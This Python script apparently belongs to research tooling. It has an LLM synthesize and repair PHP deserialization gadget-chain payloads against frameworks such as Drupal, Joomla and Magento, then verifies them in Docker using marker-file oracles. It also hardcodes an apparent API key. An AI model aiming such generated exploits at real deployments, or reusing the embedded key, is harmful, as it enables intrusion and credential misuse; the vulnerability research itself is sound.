#!/usr/bin/env python3
"""pgadget SYNTHESIZE + VERIFY (the paper's value & environment axes).

For a discovered chain: assemble guard-aware context -> LLM (glm-5.3-flash) emits
(a) builder.php (stub classes + object graph; PHP object handles give r:/R: natively,
    enums as standalone stubs) and (b) an environment plan + effect oracle spec.
Execute for real: generate payload bytes -> apply environment -> strict harness
(the only operation is unserialize()) -> oracle verdict. On failure feed back
(stderr + fs-delta) and repair, up to N rounds. A chain is REPORTED as fired only
when the oracle passes; everything else stays a candidate.

usage: python3 synth.py <project> <chain_selector>   # chain_selector: entry-short[:sink-func]
"""
import json, sys, pathlib, subprocess, shutil, urllib.request, re, os

DATA = pathlib.Path(__file__).parent / "data"
KEY = "b02f6cd66d094528ad7dbc525df02990.U6iAeuw01mshisOT"
API = "https://open.bigmodel.cn/api/paas/v4/chat/completions"
MODEL = "glm-5.3-flash"

# environment adapters per project: php image, bootstrap, workdir-relative setup
ADAPTERS = {
    "monolog":  {"php": "php:8.1-cli", "boot": "vendor/autoload.php"},
    "grav":     {"php": "php:8.2-cli", "boot": "vendor/autoload.php"},
    "snappy":   {"php": "php:8.2-cli", "boot": "vendor/autoload.php"},
    "phpexcel": {"php": "php:7.4-cli", "boot": "vendor/autoload.php"},
    "dompdf":   {"php": "php:8.1-cli", "boot": "vendor/autoload.php"},
    "drupal7":  {"php": "php:7.4-cli", "boot": "vendor/autoload.php"},
    "cakephp":  {"php": "php:8.2-cli", "boot": "vendor/autoload.php"},
    "laminas":  {"php": "php:8.3-cli", "boot": "vendor/autoload.php"},
    "joomla":   {"php": "php:8.3-cli", "boot": "bootstrap_pgadget.php"},
    "magento2": {"php": "php:8.3-cli", "boot": "vendor/autoload.php"},
}

def chat(system, user, max_tokens=12000):
    body = json.dumps({"model": MODEL, "thinking": {"type": "disabled"},
                       "messages": [{"role": "system", "content": system},
                                    {"role": "user", "content": user}],
                       "max_tokens": max_tokens, "temperature": 0}).encode()
    req = urllib.request.Request(API, data=body, headers={
        "Authorization": f"Bearer {KEY}", "Content-Type": "application/json"})
    for _ in range(3):
        try:
            with urllib.request.urlopen(req, timeout=180) as r:
                return json.loads(r.read())["choices"][0]["message"]["content"]
        except Exception as e:
            print(f"  llm retry: {e}", file=sys.stderr)
    return ""

def jload(text):
    text = re.sub(r'^```(json)?|```$', '', text.strip(), flags=re.M)
    m = re.search(r'\{.*\}', text, re.S)
    if not m:
        return None
    try:
        return json.loads(m.group(0))
    except Exception:
        return None

def docker(image, cmd, opts=(), timeout=180):
    return subprocess.run(["docker", "run", "--rm", "-v", f"{REPRO}:/data/phpggc-hunt", *opts, image, *cmd],
                          capture_output=True, text=True, timeout=timeout)

REPRO = None

def load_universe(project):
    recs = []
    f = DATA / f"{project}.jsonl"
    for line in open(f):
        recs.append(json.loads(line))
    return recs

def chain_context(project, chain, uni):
    by_short = {}
    for r in uni:
        by_short.setdefault(r['short'], []).append(r)
    hops = []
    for h in chain['path']:
        rs = by_short.get(h['class']) or [None]
        m = None
        for r in rs:
            if r:
                for mm in r['methods']:
                    if mm['name'] == h['method']:
                        m = mm
                        break
            if m:
                break
        if m is None and rs and rs[0]:
            # inherited body: search ancestors by extends chain
            cur = rs[0]
            seen = set()
            while cur is not None and cur['fqcn'] not in seen:
                seen.add(cur['fqcn'])
                for mm in cur['methods']:
                    if mm['name'] == h['method']:
                        m = mm
                        break
                if m:
                    break
                ex = (cur.get('extends') or '').split('\\')[-1]
                cur = (by_short.get(ex) or [None])[0]
        hops.append({'cls': h['class'], 'meth': h['method'],
                     'src': (m['src'][:1800] if m else '(body not found)'),
                     'guards': (m.get('guards') or []) if m else [],
                     'reads': (m.get('prop_reads') or [])[:12] if m else []})
    return hops

SYS = "You are a PHP deserialization exploit engineer. You output STRICT JSON only, no prose."

PROMPT = """Target: a PHP POP gadget chain discovered by static analysis. Make it FIRE for real.

Project: {project} (real classes exist under its source tree; the strict harness only runs unserialize()).

Chain (entry -> ... -> sink):
{hops}

Sink functions at terminal: {sinks}
Entry class (outermost object; destructors run outer-first): {entry}

Task: emit JSON with:
1. "builder_php": a STRING (not object!) containing a COMPLETE standalone PHP script that:
   - defines same-name STUB classes with the properties the chain needs, using BRACED namespace blocks ONLY (declare each namespace then wrap its code in curly braces), because a global scaffold block is appended at file end
     (guess names/types from the guards/reads below and the sources),
   - builds the object graph (PHP object handles give r:/R: automatically; enums as stub enums),
   - ends with: echo serialize($root);
   - stderr clean; the payload's sink arguments must point at the workdir paths below.
2. "env": list of {{"action":"mkfile","path":..,"content":..}} | {{"action":"mkdir","path":..}} |
   {{"action":"utime","path":..,"ts":1000000000}} | {{"action":"symlink","src":..,"dst":..}} |
   {{"action":"faketime","ts":"YYYY-MM-DD HH:MM:SS"}} steps the chain needs (victim files, planted
   PHP, secrets, clock windows, needed parent dirs).
3. "oracle": EXACTLY this shape (no other fields, no other shape):
   {{"type": "marker_file", "path": "<workdir>/marker.txt", "token": "PGDXYZ"}}
   where type is one of marker_file|victim_gone|target_file|stdout_token — how to PROVE the effect:
   CMD/CODE/FI: the command/planted PHP writes a unique token to marker file;
   FD: a victim file that must disappear; FW: file that must appear with token;
   FR: a secret file whose token must appear on stdout.
All filesystem paths must be absolute under {workdir}.
Guards you must satisfy with property values (from the code): {guards}
The oracle path/token are FIXED by the system: {fixed_paths}
- if effect = command exec / code exec / include: the payload's command or planted PHP must write
  the token {token} into marker.txt (echo {token} > marker.txt style, absolute path).
- if effect = file write: the chain must write content containing {token} into target.txt.
- if effect = file delete: env must create victim.txt; it must disappear.
- if effect = file read: env must create secret.txt containing {token}; token must reach stdout.
Return JSON: {{"builder_php": "...", "env": [...], "oracle": {{"type": "...", "path": "...", "token": "{token}"}}}}"""


SCAFFOLD = r"""
namespace {
\ini_set('display_errors', 'stderr');
// pgadget scaffold: strip null/uninitialized props (typed-prop safe) then serialize
(function($__root) {
  $__seen = [];
  $__fix = function($o) use (&$__fix, &$__seen) {
    if (!is_object($o) || $o instanceof UnitEnum || $o instanceof DateTimeInterface) return;
    $__id = spl_object_id($o);
    if (isset($__seen[$__id])) return;
    $__seen[$__id] = 1;
    foreach (array_keys(get_object_vars($o)) as $k) {
      $v = $o->$k;
      if ($v === null) { unset($o->$k); continue; }
      if (is_array($v)) { foreach ($v as $vv) $__fix($vv); }
      $__fix($v);
    }
  };
  $__fix($__root);
  echo serialize($__root);
})($root);
}
"""

REPAIR = """Previous attempt FAILED.
Round __N__. Builder:
```php
__BUILDER__
```
Environment plan: __ENV__
Oracle: __ORACLE__
Harness output (stdout+stderr):
```
__LOG__
```
Filesystem delta after run: __DELTA__
You MUST return the complete corrected JSON with all three keys (builder_php, env, oracle) —
a diagnosis-only reply is a failure. Common fixes, study the harness log:
- TypeError on typed property: give it a value of the exact type. Typed enum property (e.g.
  Monolog Level) => the property value must be an enum case INSTANCE (declare a stub backed
  enum with a named case, then assign the case constant). Typed array => empty array. Never null.
- Guard must be satisfied (e.g. buffering=true, activation level low enough to activate, or
  buffer seeded with a record whose level passes the filter so the inner handler runs).
- Class/property names must match the real framework exactly (see sources above).
- __PHP_Incomplete_Class in the log means a payload class name does not exist in the project:
  copy class names VERBATIM from the sources/chain; never invent or shorten names.
- Do NOT emit your own "echo serialize(...)" — a scaffold appends it.
Return JSON with keys builder_php, env, oracle."""

def apply_env(env, workdir):
    for step in env:
        a = step.get('action')
        p = step.get('path') or step.get('dst')
        try:
            if a == 'mkfile':
                pathlib.Path(p).parent.mkdir(parents=True, exist_ok=True)
                pathlib.Path(p).write_text(step.get('content') or '')
            elif a == 'mkdir':
                pathlib.Path(p).mkdir(parents=True, exist_ok=True)
            elif a == 'utime':
                os.utime(step['path'], (step.get('ts', 1000000000),) * 2)
            elif a == 'symlink':
                pathlib.Path(step['dst']).parent.mkdir(parents=True, exist_ok=True)
                if not pathlib.Path(step['dst']).exists():
                    os.symlink(step['src'], step['dst'])
        except Exception as e:
            print(f"  env {a} {p}: {e}", file=sys.stderr)

def oracle_check(oracle, workdir, output):
    t = oracle.get('type')
    p = oracle.get('path')
    if isinstance(p, str):
        p = p.replace('/data/phpggc-hunt/projects/' , str(workdir.parent.parent.parent.parent) + '/projects/')
        p = p.replace(str(workdir), str(workdir))
    try:
        if t == 'marker_file':
            return pathlib.Path(p).exists() and oracle.get('token', '') in pathlib.Path(p).read_text()
        if t == 'target_file':
            return pathlib.Path(p).exists() and oracle.get('token', '') in pathlib.Path(p).read_text()
        if t == 'victim_gone':
            return not pathlib.Path(p).exists()
        if t == 'stdout_token':
            return oracle.get('token', '') in output
    except Exception:
        return False
    return False

def synth_chain(project, chain, uni, rounds=int(__import__('os').environ.get('PGD_ROUNDS', '5'))):
    ad = ADAPTERS[project]
    cid = f"{chain['entry'].split(chr(92))[-1]}_{sorted(set(f for f, _ in chain['sinks']))[0] if chain['sinks'] else 'x'}"
    workdir = REPRO / "projects" / project / "pgadget_synth" / re.sub(r'[^A-Za-z0-9_-]', '_', cid)[:60]
    if workdir.exists():
        shutil.rmtree(workdir)
    workdir.mkdir(parents=True)
    cont_workdir = f"/data/phpggc-hunt/projects/{project}/pgadget_synth/{workdir.name}"

    token = "PGD_" + re.sub(r'[^A-Z0-9]', '_', cid.upper())[:24]
    fixed = {'marker_file': (workdir / 'marker.txt', token),
             'target_file': (workdir / 'target.txt', token),
             'victim_gone': (workdir / 'victim.txt', None),
             'stdout_token': (workdir / 'secret.txt', token)}
    hops = chain_context(project, chain, uni)
    hops_txt = "\n".join(
        f"{i+1}. {h['cls']}::{h['meth']}  guards={h['guards']} reads={h['reads']}\n```php\n{h['src'][:900]}\n```"
        for i, h in enumerate(hops))
    all_guards = sorted({g for h in hops for g in h['guards']})
    prompt = PROMPT.format(project=project, hops=hops_txt[:9000],
                           sinks=[f for f, _ in chain['sinks']],
                           entry=chain['entry'], workdir=cont_workdir, guards=all_guards,
                           fixed_paths=json.dumps({k: str(v[0]) for k, v in fixed.items()}),
                           token=token)
    log = ""
    builder, env_plan, oracle, fs_delta = "", [], {}, []
    for rnd in range(1, rounds + 1):
        msg = prompt if rnd == 1 else (REPAIR
            .replace('__N__', str(rnd))
            .replace('__BUILDER__', builder[:3000])
            .replace('__ENV__', json.dumps(env_plan)[:600])
            .replace('__ORACLE__', json.dumps(oracle))
            .replace('__LOG__', log[:2500])
            .replace('__DELTA__', json.dumps(fs_delta)[:600]))
        out = chat(SYS, msg)
        d = jload(out)
        if d and 'builder' in d and 'builder_php' not in d:
            d['builder_php'] = d['builder']
        if not d or 'builder_php' not in d:
            log = f"RESPONSE REJECTED: missing builder_php (reply had keys {list(d)[:6] if isinstance(d, dict) else type(d).__name__}). ALWAYS include the complete builder_php, env, oracle."
            print(f"  round {rnd}: missing builder_php", file=sys.stderr)
            continue
        if not isinstance(d.get('oracle'), dict):
            log = "ORACLE SCHEMA VIOLATION: oracle must be an object {type,path,token}; type in marker_file|victim_gone|target_file|stdout_token"
            continue
        builder = d['builder_php']
        if not isinstance(builder, str):
            if isinstance(builder, dict):
                builder = builder.get('code') or builder.get('php') or builder.get('content') or json.dumps(builder)
            else:
                builder = str(builder)
        env_plan, oracle = d.get('env') or [], d.get('oracle') or {}
        # remove any LLM serialize/echo tail; our scaffold owns the epilogue
        builder = re.sub(r"echo\s+serialize\s*\([^;]*\)\s*;?", "", builder)
        if builder.rstrip().endswith('?>'):
            builder = builder.rstrip()[:-2]
        bfile = workdir / "builder.php"
        bfile.write_text(builder + "\n" + SCAFFOLD)
        r = docker(ad['php'], ["php", f"{cont_workdir}/builder.php"],
                   opts=["-w", "/data/phpggc-hunt"])
        if r.returncode != 0 or not r.stdout:
            log = (r.stdout + r.stderr)[-3000:]
            print(f"  round {rnd}: builder failed", file=sys.stderr)
            continue
        m0 = min([i for i in (r.stdout.find('O:'), r.stdout.find('a:'), r.stdout.find('C:')) if i >= 0] or [-1])
        if m0 < 0:
            log = (r.stdout + r.stderr)[-2000:]
            print(f"  round {rnd}: builder produced no serialized payload", file=sys.stderr)
            continue
        ser = workdir / "payload.ser"
        ser.write_bytes(r.stdout[m0:].encode('latin-1', 'ignore'))
        def _rw(e):
            if not isinstance(e, dict):
                return None
            e = dict(e)
            for k in ('path', 'dst', 'src', 'content'):
                if isinstance(e.get(k), str):
                    e[k] = e[k].replace(cont_workdir, str(workdir))
            return e
        apply_env([x for x in (_rw(e) for e in env_plan) if x], workdir)
        before = {str(p) for p in workdir.rglob('*')}
        faketime = next((e['ts'] for e in env_plan if isinstance(e, dict) and e.get('action') == 'faketime'), None)
        image, opts = ad['php'], ["-w", f"/data/phpggc-hunt/projects/{project}"]
        if faketime:
            image = "hunt-php83-ft"
            opts = ["--env", "LD_PRELOAD=/usr/local/lib/libfaketime.so.1",
                    "--env", f"FAKETIME={faketime}", *opts]
        t = oracle.get('type') if isinstance(oracle, dict) else None
        if t not in fixed:
            t = 'marker_file'
        fp, ft = fixed[t]
        oracle = {'type': t, 'path': str(fp), 'token': ft or ''}
        # clean previous round artifacts so oracle cannot pass on stale evidence
        for f in (workdir / 'marker.txt', workdir / 'target.txt', workdir / 'secret.txt'):
            if f.exists():
                f.unlink()
        if t == 'victim_gone' and not (workdir / 'victim.txt').exists():
            (workdir / 'victim.txt').write_text('VICTIM')
        hr = docker(image, ["php", "/data/phpggc-hunt/harness/strict_unserialize.php", ad['boot'],
                            f"{cont_workdir}/payload.ser"], opts=opts, timeout=120)
        output = hr.stdout + hr.stderr
        log = output[-3000:]
        after = {str(p) for p in workdir.rglob('*')}
        fs_delta = sorted(x.replace(str(workdir), '') for x in after - before)[:12]
        if "BEFORE_UNSERIALIZE" not in output:
            print(f"  round {rnd}: harness did not run ({log[:200]})", file=sys.stderr)
            continue
        if oracle_check(oracle, workdir, output):
            return {'chain': cid, 'fired': True, 'rounds': rnd, 'oracle': oracle,
                    'payload_bytes': len(r.stdout), 'evidence': {'stdout': output[-1500:],
                                                                 'delta': fs_delta}}
        print(f"  round {rnd}: oracle fail ({oracle.get('type')})", file=sys.stderr)
    return {'chain': cid, 'fired': False, 'rounds': rounds, 'oracle': oracle if 'oracle' in dir() else None}

def main():
    global REPRO
    REPRO = pathlib.Path(__file__).resolve().parent.parent.parent
    project = sys.argv[1]
    sel = sys.argv[2]
    entry_short, _, sinkfn = sel.partition(':')
    uni = load_universe(project)
    chains = [json.loads(l) for l in open(DATA / f"chains_{project}.json")]
    cands = [c for c in chains if c['entry'].split('\\')[-1] == entry_short
             and (not sinkfn or any(f == sinkfn for f, _ in c['sinks']))]
    if not cands:
        print("no candidate chain", file=sys.stderr)
        sys.exit(1)
    cands.sort(key=lambda c: len(c['path']))
    import os
    for sel_i in range(int(os.environ.get('PGD_TRY', '1'))):
        res = synth_chain(project, cands[sel_i], uni)
        if res.get('fired'):
            break
    print(json.dumps(res, indent=1)[:1500])
    json.dump(res, open(DATA / f"synth_{project}_{entry_short}.json", "w"), indent=1)

if __name__ == '__main__':
    main()
